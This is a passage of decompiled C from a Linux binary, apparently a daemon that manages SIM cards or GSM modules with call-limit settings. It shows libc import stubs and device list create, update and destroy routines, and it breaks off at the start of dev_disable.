
/* FUNCTION _init @ 08048e70 */

int _init(EVP_PKEY_CTX *ctx)

{
  int iVar1;
  
  call_gmon_start();
  frame_dummy();
  iVar1 = __do_global_ctors_aux();
  return iVar1;
}



/* FUNCTION FUN_08048e88 @ 08048e88 */

void FUN_08048e88(void)

{
  (*(code *)PTR_080670ec)();
  return;
}



/* FUNCTION abort @ 08048e98 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void abort(void)

{
  (*(code *)PTR_abort_080670f0)();
  return;
}



/* FUNCTION __errno_location @ 08048ea8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int * __errno_location(void)

{
  int *piVar1;
  
  piVar1 = (int *)(*(code *)PTR___errno_location_080670f4)();
  return piVar1;
}



/* FUNCTION inet_ntop @ 08048eb8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * inet_ntop(int __af,void *__cp,char *__buf,socklen_t __len)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_inet_ntop_080670f8)();
  return pcVar1;
}



/* FUNCTION sprintf @ 08048ec8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sprintf(char *__s,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_sprintf_080670fc)();
  return iVar1;
}



/* FUNCTION srand @ 08048ed8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void srand(uint __seed)

{
  (*(code *)PTR_srand_08067100)();
  return;
}



/* FUNCTION open @ 08048ee8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int open(char *__file,int __oflag,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_open_08067104)();
  return iVar1;
}



/* FUNCTION connect @ 08048ef8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_connect_08067108)();
  return iVar1;
}



/* FUNCTION mmap @ 08048f08 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * mmap(void *__addr,size_t __len,int __prot,int __flags,int __fd,__off_t __offset)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_mmap_0806710c)();
  return pvVar1;
}



/* FUNCTION getpid @ 08048f18 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t getpid(void)

{
  __pid_t _Var1;
  
  _Var1 = (*(code *)PTR_getpid_08067110)();
  return _Var1;
}



/* FUNCTION strerror @ 08048f28 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strerror(int __errnum)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strerror_08067114)();
  return pcVar1;
}



/* FUNCTION getsockname @ 08048f38 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockname(int __fd,sockaddr *__addr,socklen_t *__len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_getsockname_08067118)();
  return iVar1;
}



/* FUNCTION __cxa_atexit @ 08048f48 */

void __cxa_atexit(void)

{
  (*(code *)PTR___cxa_atexit_0806711c)();
  return;
}



/* FUNCTION memcmp @ 08048f58 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int memcmp(void *__s1,void *__s2,size_t __n)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_memcmp_08067120)();
  return iVar1;
}



/* FUNCTION random @ 08048f68 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long random(void)

{
  long lVar1;
  
  lVar1 = (*(code *)PTR_random_08067124)();
  return lVar1;
}



/* FUNCTION signal @ 08048f78 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__sighandler_t signal(int __sig,__sighandler_t __handler)

{
  __sighandler_t p_Var1;
  
  p_Var1 = (__sighandler_t)(*(code *)PTR_signal_08067128)();
  return p_Var1;
}



/* FUNCTION __gmon_start__ @ 08048f88 */

void __gmon_start__(void)

{
  (*(code *)PTR___gmon_start___0806712c)();
  return;
}



/* FUNCTION realloc @ 08048f98 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * realloc(void *__ptr,size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_realloc_08067130)();
  return pvVar1;
}



/* FUNCTION localtime @ 08048fa8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

tm * localtime(time_t *__timer)

{
  tm *ptVar1;
  
  ptVar1 = (tm *)(*(code *)PTR_localtime_08067134)();
  return ptVar1;
}



/* FUNCTION strchr @ 08048fb8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strchr(char *__s,int __c)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strchr_08067138)();
  return pcVar1;
}



/* FUNCTION vsnprintf @ 08048fc8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int vsnprintf(char *__s,size_t __maxlen,char *__format,__gnuc_va_list __arg)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_vsnprintf_0806713c)();
  return iVar1;
}



/* FUNCTION recv @ 08048fd8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recv(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_recv_08067140)();
  return sVar1;
}



/* FUNCTION getenv @ 08048fe8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * getenv(char *__name)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_getenv_08067144)();
  return pcVar1;
}



/* FUNCTION calloc @ 08048ff8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * calloc(size_t __nmemb,size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_calloc_08067148)();
  return pvVar1;
}



/* FUNCTION strncpy @ 08049008 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strncpy(char *__dest,char *__src,size_t __n)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strncpy_0806714c)();
  return pcVar1;
}



/* FUNCTION write @ 08049018 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t write(int __fd,void *__buf,size_t __n)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_write_08067150)();
  return sVar1;
}



/* FUNCTION sendto @ 08049028 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_sendto_08067154)();
  return sVar1;
}



/* FUNCTION listen @ 08049038 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int listen(int __fd,int __n)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_listen_08067158)();
  return iVar1;
}



/* FUNCTION sendmsg @ 08049048 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendmsg(int __fd,msghdr *__message,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_sendmsg_0806715c)();
  return sVar1;
}



/* FUNCTION fgets @ 08049058 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * fgets(char *__s,int __n,FILE *__stream)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_fgets_08067160)();
  return pcVar1;
}



/* FUNCTION memset @ 08049068 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * memset(void *__s,int __c,size_t __n)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_memset_08067164)();
  return pvVar1;
}



/* FUNCTION setitimer @ 08049078 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setitimer(__itimer_which_t __which,itimerval *__new,itimerval *__old)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setitimer_08067168)();
  return iVar1;
}



/* FUNCTION setsid @ 08049088 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t setsid(void)

{
  __pid_t _Var1;
  
  _Var1 = (*(code *)PTR_setsid_0806716c)();
  return _Var1;
}



/* FUNCTION __libc_start_main @ 08049098 */

void __libc_start_main(void)

{
  (*(code *)PTR___libc_start_main_08067170)();
  return;
}



/* FUNCTION htons @ 080490a8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t htons(uint16_t __hostshort)

{
  uint16_t uVar1;
  
  uVar1 = (*(code *)PTR_htons_08067174)();
  return uVar1;
}



/* FUNCTION read @ 080490b8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_read_08067178)();
  return sVar1;
}



/* FUNCTION perror @ 080490c8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void perror(char *__s)

{
  (*(code *)PTR_perror_0806717c)();
  return;
}



/* FUNCTION gettimeofday @ 080490d8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gettimeofday(timeval *__tv,__timezone_ptr_t __tz)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_gettimeofday_08067180)();
  return iVar1;
}



/* FUNCTION strtol @ 080490e8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long strtol(char *__nptr,char **__endptr,int __base)

{
  long lVar1;
  
  lVar1 = (*(code *)PTR_strtol_08067184)();
  return lVar1;
}



/* FUNCTION free @ 080490f8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void free(void *__ptr)

{
  (*(code *)PTR_free_08067188)();
  return;
}



/* FUNCTION accept @ 08049108 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int accept(int __fd,sockaddr *__addr,socklen_t *__addr_len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_accept_0806718c)();
  return iVar1;
}



/* FUNCTION ioctl @ 08049118 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int ioctl(int __fd,ulong __request,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_ioctl_08067190)();
  return iVar1;
}



/* FUNCTION socket @ 08049128 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_socket_08067194)();
  return iVar1;
}



/* FUNCTION dup2 @ 08049138 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int dup2(int __fd,int __fd2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_dup2_08067198)();
  return iVar1;
}



/* FUNCTION __ctype_b_loc @ 08049148 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ushort ** __ctype_b_loc(void)

{
  ushort **ppuVar1;
  
  ppuVar1 = (ushort **)(*(code *)PTR___ctype_b_loc_0806719c)();
  return ppuVar1;
}



/* FUNCTION inet_aton @ 08049158 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int inet_aton(char *__cp,in_addr *__inp)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_inet_aton_080671a0)();
  return iVar1;
}



/* FUNCTION fclose @ 08049168 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fclose(FILE *__stream)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_fclose_080671a4)();
  return iVar1;
}



/* FUNCTION ntohs @ 08049178 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t ntohs(uint16_t __netshort)

{
  uint16_t uVar1;
  
  uVar1 = (*(code *)PTR_ntohs_080671a8)();
  return uVar1;
}



/* FUNCTION fsync @ 08049188 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fsync(int __fd)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_fsync_080671ac)();
  return iVar1;
}



/* FUNCTION memcpy @ 08049198 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * memcpy(void *__dest,void *__src,size_t __n)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_memcpy_080671b0)();
  return pvVar1;
}



/* FUNCTION strtoul @ 080491a8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ulong strtoul(char *__nptr,char **__endptr,int __base)

{
  ulong uVar1;
  
  uVar1 = (*(code *)PTR_strtoul_080671b4)();
  return uVar1;
}



/* FUNCTION strlen @ 080491b8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

size_t strlen(char *__s)

{
  size_t sVar1;
  
  sVar1 = (*(code *)PTR_strlen_080671b8)();
  return sVar1;
}



/* FUNCTION fopen @ 080491c8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

FILE * fopen(char *__filename,char *__modes)

{
  FILE *pFVar1;
  
  pFVar1 = (FILE *)(*(code *)PTR_fopen_080671bc)();
  return pFVar1;
}



/* FUNCTION unlink @ 080491d8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int unlink(char *__name)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_unlink_080671c0)();
  return iVar1;
}



/* FUNCTION strcpy @ 080491e8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcpy(char *__dest,char *__src)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strcpy_080671c4)();
  return pcVar1;
}



/* FUNCTION printf @ 080491f8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int printf(char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_printf_080671c8)();
  return iVar1;
}



/* FUNCTION chdir @ 08049208 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int chdir(char *__path)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_chdir_080671cc)();
  return iVar1;
}



/* FUNCTION bind @ 08049218 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int bind(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_bind_080671d0)();
  return iVar1;
}



/* FUNCTION atol @ 08049228 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long atol(char *__nptr)

{
  long lVar1;
  
  lVar1 = (*(code *)PTR_atol_080671d4)();
  return lVar1;
}



/* FUNCTION atoi @ 08049238 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int atoi(char *__nptr)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_atoi_080671d8)();
  return iVar1;
}



/* FUNCTION strcasecmp @ 08049248 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcasecmp(char *__s1,char *__s2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strcasecmp_080671dc)();
  return iVar1;
}



/* FUNCTION srandom @ 08049258 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void srandom(uint __seed)

{
  (*(code *)PTR_srandom_080671e0)();
  return;
}



/* FUNCTION close @ 08049268 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int close(int __fd)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_close_080671e4)();
  return iVar1;
}



/* FUNCTION fwrite @ 08049278 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

size_t fwrite(void *__ptr,size_t __size,size_t __n,FILE *__s)

{
  size_t sVar1;
  
  sVar1 = (*(code *)PTR_fwrite_080671e8)();
  return sVar1;
}



/* FUNCTION fprintf @ 08049288 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fprintf(FILE *__stream,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_fprintf_080671ec)();
  return iVar1;
}



/* FUNCTION time @ 08049298 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

time_t time(time_t *__timer)

{
  time_t tVar1;
  
  tVar1 = (*(code *)PTR_time_080671f0)();
  return tVar1;
}



/* FUNCTION malloc @ 080492a8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * malloc(size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_malloc_080671f4)();
  return pvVar1;
}



/* FUNCTION gethostname @ 080492b8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gethostname(char *__name,size_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_gethostname_080671f8)();
  return iVar1;
}



/* FUNCTION poll @ 080492c8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int poll(pollfd *__fds,nfds_t __nfds,int __timeout)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_poll_080671fc)();
  return iVar1;
}



/* FUNCTION readlink @ 080492d8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t readlink(char *__path,char *__buf,size_t __len)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_readlink_08067200)();
  return sVar1;
}



/* FUNCTION strcat @ 080492e8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcat(char *__dest,char *__src)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strcat_08067204)();
  return pcVar1;
}



/* FUNCTION send @ 080492f8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t send(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_send_08067208)();
  return sVar1;
}



/* FUNCTION recvmsg @ 08049308 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvmsg(int __fd,msghdr *__message,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_recvmsg_0806720c)();
  return sVar1;
}



/* FUNCTION fork @ 08049318 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t fork(void)

{
  __pid_t _Var1;
  
  _Var1 = (*(code *)PTR_fork_08067210)();
  return _Var1;
}



/* FUNCTION setsockopt @ 08049328 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setsockopt_08067214)();
  return iVar1;
}



/* FUNCTION bzero @ 08049338 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void bzero(void *__s,size_t __n)

{
  (*(code *)PTR_bzero_08067218)();
  return;
}



/* FUNCTION sscanf @ 08049348 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sscanf(char *__s,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_sscanf_0806721c)();
  return iVar1;
}



/* FUNCTION __fxstat @ 08049358 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int __fxstat(int __ver,int __fildes,stat *__stat_buf)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR___fxstat_08067220)();
  return iVar1;
}



/* FUNCTION htonl @ 08049368 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint32_t htonl(uint32_t __hostlong)

{
  uint32_t uVar1;
  
  uVar1 = (*(code *)PTR_htonl_08067224)();
  return uVar1;
}



/* FUNCTION strncmp @ 08049378 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strncmp(char *__s1,char *__s2,size_t __n)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strncmp_08067228)();
  return iVar1;
}



/* FUNCTION vfprintf @ 08049388 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int vfprintf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_vfprintf_0806722c)();
  return iVar1;
}



/* FUNCTION munmap @ 08049398 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int munmap(void *__addr,size_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_munmap_08067230)();
  return iVar1;
}



/* FUNCTION getsockopt @ 080493a8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t *__optlen)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_getsockopt_08067234)();
  return iVar1;
}



/* FUNCTION snprintf @ 080493b8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_snprintf_08067238)();
  return iVar1;
}



/* FUNCTION strdup @ 080493c8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strdup(char *__s)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strdup_0806723c)();
  return pcVar1;
}



/* FUNCTION gethostbyname @ 080493d8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

hostent * gethostbyname(char *__name)

{
  hostent *phVar1;
  
  phVar1 = (hostent *)(*(code *)PTR_gethostbyname_08067240)();
  return phVar1;
}



/* FUNCTION recvfrom @ 080493e8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_recvfrom_08067244)();
  return sVar1;
}



/* FUNCTION strcmp @ 080493f8 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcmp(char *__s1,char *__s2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strcmp_08067248)();
  return iVar1;
}



/* FUNCTION setenv @ 08049408 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setenv(char *__name,char *__value,int __replace)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setenv_0806724c)();
  return iVar1;
}



/* FUNCTION exit @ 08049418 */

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void exit(int __status)

{
  (*(code *)PTR_exit_08067250)();
  return;
}



/* FUNCTION _start @ 08049430 */

void processEntry _start(undefined4 param_1,undefined4 param_2,undefined1 param_3)

{
  undefined1 auStack_4 [4];
  
  __libc_start_main(main,param_2,&param_3,__libc_csu_init,__libc_csu_fini,param_1,auStack_4);
  do {
                    /* WARNING: Do nothing block with infinite loop */
  } while( true );
}



/* FUNCTION call_gmon_start @ 08049454 */

undefined4 call_gmon_start(void)

{
  undefined4 uStack_c;
  
  if (PTR___gmon_start___080670dc != (undefined *)0x0) {
    __gmon_start__();
  }
  return uStack_c;
}



/* FUNCTION __do_global_dtors_aux @ 08049480 */

/* WARNING: Removing unreachable block (ram,0x080494a9) */
/* WARNING: Removing unreachable block (ram,0x080494b0) */

void __do_global_dtors_aux(void)

{
  if (completed_5791 == '\0') {
    completed_5791 = '\x01';
  }
  return;
}



/* FUNCTION frame_dummy @ 080494e0 */

/* WARNING: Removing unreachable block (ram,0x080494f8) */

void frame_dummy(void)

{
  return;
}



/* FUNCTION dev_create @ 08049504 */

undefined4 *
dev_create(undefined4 param_1,undefined4 param_2,undefined2 param_3,undefined2 param_4,
          undefined2 param_5,char param_6,char *param_7,uint param_8,undefined4 param_9,
          undefined4 param_10,undefined1 param_11,undefined1 param_12,undefined1 param_13,
          undefined1 param_14,char *param_15)

{
  char *pcVar1;
  undefined4 uVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined4 *local_48;
  
  local_48 = malloc(0x38);
  if (local_48 == (undefined4 *)0x0) {
    logsyserr(0,"dev_create","dev.c",0x15);
    local_48 = (undefined4 *)0x0;
  }
  else {
    puVar4 = local_48;
    for (iVar3 = 0xe; iVar3 != 0; iVar3 = iVar3 + -1) {
      *puVar4 = 0;
      puVar4 = puVar4 + 1;
    }
    *local_48 = param_1;
    local_48[1] = param_2;
    *(undefined2 *)((int)local_48 + 10) = param_3;
    *(undefined2 *)(local_48 + 2) = param_4;
    *(undefined2 *)(local_48 + 3) = param_5;
    *(char *)((int)local_48 + 0xe) = param_6;
    pcVar1 = strdup(param_15);
    local_48[10] = pcVar1;
    local_48[7] = param_8 & 0xff;
    if (param_6 == '\x01') {
      if ((param_7 != (char *)0x0) && (*param_7 != '\0')) {
        pcVar1 = strdup(param_7);
        local_48[0xb] = pcVar1;
      }
      local_48[8] = param_9;
      local_48[9] = param_10;
      *(undefined1 *)(local_48 + 6) = param_11;
      *(undefined1 *)((int)local_48 + 0x19) = param_12;
      *(undefined1 *)((int)local_48 + 0x1a) = param_13;
      *(undefined1 *)((int)local_48 + 0x1b) = param_14;
      uVar2 = create_datalist();
      local_48[0xd] = uVar2;
      if (local_48[0xd] == 0) {
        logsyserr(0,"dev_create","dev.c",0x2c);
        return (undefined4 *)0x0;
      }
      datalist_init(local_48[0xd]);
    }
  }
  return local_48;
}



/* FUNCTION dev_sch_destroy @ 080496e4 */

void dev_sch_destroy(int param_1)

{
  void *__ptr;
  int local_c;
  
  local_c = datalist_first(*(undefined4 *)(param_1 + 0x34));
  while( true ) {
    if (local_c == 0) {
      return;
    }
    __ptr = (void *)datalist_itdata(local_c);
    if (__ptr == (void *)0x0) break;
    local_c = datalist_next(local_c);
    datalist_remove_data(*(undefined4 *)(param_1 + 0x34),__ptr);
    free(__ptr);
  }
  return;
}



/* FUNCTION dev_destroy @ 08049747 */

void dev_destroy(int *param_1)

{
  int iVar1;
  undefined4 local_18;
  
  iVar1 = *param_1;
  cli_update(iVar1,param_1[1],*(undefined1 *)((int)param_1 + 0xe));
  if (*(char *)((int)param_1 + 0xe) == '\x01') {
    local_18 = *(undefined4 *)(iVar1 + 0x24);
  }
  else {
    local_18 = *(undefined4 *)(iVar1 + 0x28);
  }
  datalist_remove_data(local_18,param_1);
  if (param_1[10] != 0) {
    free((void *)param_1[10]);
  }
  if (param_1[0xb] != 0) {
    free((void *)param_1[0xb]);
  }
  dev_sch_destroy(param_1);
  free(param_1);
  return;
}



/* FUNCTION dev_update @ 080497f1 */

undefined4
dev_update(int param_1,int param_2,short param_3,short param_4,short param_5,char param_6,
          char *param_7,byte param_8,int param_9,int param_10,char param_11,char param_12,
          char param_13,char param_14,char *param_15)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  char *local_70;
  undefined4 local_6c;
  undefined4 local_68;
  int local_24;
  uint local_14;
  
  if (param_6 == '\x02') {
    local_70 = "Module";
  }
  else {
    local_70 = "SIM";
  }
  dlog(0,"dev_update","dev.c",0x58,
       "dev update: gid=%d aid=%d id=%d type=%s key=%s lid=%d limit_t=%d limit_u=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,param_3,param_4,param_2,local_70,param_15,param_5,param_9,param_10,(int)param_11,
       (int)param_12,(int)param_13,(int)param_14);
  if (param_6 == '\x01') {
    local_6c = *(undefined4 *)(param_1 + 0x24);
  }
  else {
    local_6c = *(undefined4 *)(param_1 + 0x28);
  }
  local_24 = datalist_first(local_6c);
  while( true ) {
    if (local_24 == 0) {
      iVar3 = dev_create(param_1,param_2,param_3,param_4,param_5,param_6,param_7,param_8,param_9,
                         param_10,param_11,param_12,param_13,param_14,param_15);
      if (iVar3 == 0) {
        local_68 = 0xffffffff;
      }
      else {
        datalist_append(local_6c,iVar3);
        local_68 = 0;
      }
      return local_68;
    }
    iVar3 = datalist_itdata(local_24);
    if (*(int *)(iVar3 + 4) == param_2) break;
    local_24 = datalist_next(local_24);
  }
  local_14 = (uint)(*(short *)(iVar3 + 10) != param_3);
  *(short *)(iVar3 + 10) = param_3;
  if (*(short *)(iVar3 + 8) != param_4) {
    local_14 = local_14 + 1;
  }
  *(short *)(iVar3 + 8) = param_4;
  if (*(short *)(iVar3 + 0xc) != param_5) {
    local_14 = local_14 + 1;
  }
  *(short *)(iVar3 + 0xc) = param_5;
  if ((*(int *)(iVar3 + 0x28) != 0) &&
     (iVar1 = strcmp(*(char **)(iVar3 + 0x28),param_15), iVar1 != 0)) {
    local_14 = local_14 + 1;
  }
  if (*(int *)(iVar3 + 0x28) != 0) {
    free(*(void **)(iVar3 + 0x28));
  }
  pcVar2 = strdup(param_15);
  *(char **)(iVar3 + 0x28) = pcVar2;
  if (param_6 == '\x01') {
    if ((param_7 == (char *)0x0) || (*param_7 == '\0')) {
      if (*(int *)(iVar3 + 0x2c) != 0) {
        if (*(int *)(iVar3 + 0x2c) != 0) {
          free(*(void **)(iVar3 + 0x2c));
        }
        *(undefined4 *)(iVar3 + 0x2c) = 0;
        local_14 = local_14 + 1;
      }
    }
    else if ((*(int *)(iVar3 + 0x2c) == 0) ||
            (iVar1 = strcmp(*(char **)(iVar3 + 0x2c),param_7), iVar1 != 0)) {
      if (*(int *)(iVar3 + 0x2c) != 0) {
        free(*(void **)(iVar3 + 0x2c));
      }
      pcVar2 = strdup(param_7);
      *(char **)(iVar3 + 0x2c) = pcVar2;
      local_14 = local_14 + 1;
    }
    else {
    }
    if (*(int *)(iVar3 + 0x20) != param_9) {
      local_14 = local_14 + 1;
    }
    *(int *)(iVar3 + 0x20) = param_9;
    if (*(int *)(iVar3 + 0x24) != param_10) {
      local_14 = local_14 + 1;
    }
    *(int *)(iVar3 + 0x24) = param_10;
    if ((uint)param_8 != *(uint *)(iVar3 + 0x1c)) {
      local_14 = local_14 + 1;
    }
    *(uint *)(iVar3 + 0x1c) = (uint)param_8;
  }
  if (*(char *)(iVar3 + 0x18) != param_11) {
    local_14 = local_14 + 1;
  }
  *(char *)(iVar3 + 0x18) = param_11;
  if (*(char *)(iVar3 + 0x19) != param_12) {
    local_14 = local_14 + 1;
  }
  *(char *)(iVar3 + 0x19) = param_12;
  if (*(char *)(iVar3 + 0x1a) != param_13) {
    local_14 = local_14 + 1;
  }
  *(char *)(iVar3 + 0x1a) = param_13;
  if (*(char *)(iVar3 + 0x1b) != param_14) {
    local_14 = local_14 + 1;
  }
  *(char *)(iVar3 + 0x1b) = param_14;
  if (local_14 != 0) {
    cli_update(param_1,param_2,param_6);
  }
  return 0;
}



/* FUNCTION dev_disable @ 08049c95 */

undefined4 dev_disable(int param_1,int param_2,char param_3,char param_4)

{
  char cVar1;
